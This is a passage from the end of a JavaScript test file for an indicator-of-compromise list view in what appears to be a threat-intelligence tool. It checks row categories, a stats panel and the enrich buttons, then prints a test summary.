        assert.ok(list.innerHTML.includes(`data-type="${cat}"`), cat + ' row missing');
      }
      const stats = document.getElementById('iocStats').innerHTML;
      assert.ok(stats.includes('Registry') && stats.includes('Fingerprints'), stats);
      // Only the one enrichable row (IPv4 1.2.3.4) gets an Enrich button.
      const buttons = (list.innerHTML.match(/class="row-enrich-btn"/g) || []).length;
      assert.strictEqual(buttons, 1, 'enrich buttons: ' + buttons);
    } finally {
      results.__setQuerySelector('.ioc-list', null);
      document.__setQuerySelector('.ioc-count', null);
      toolkit.enableGraph = prevGraph;
    }
  });

  console.log('\n========================================');
  console.log('Test Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  console.log('========================================');
  process.exit(failed > 0 ? 1 : 0);
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
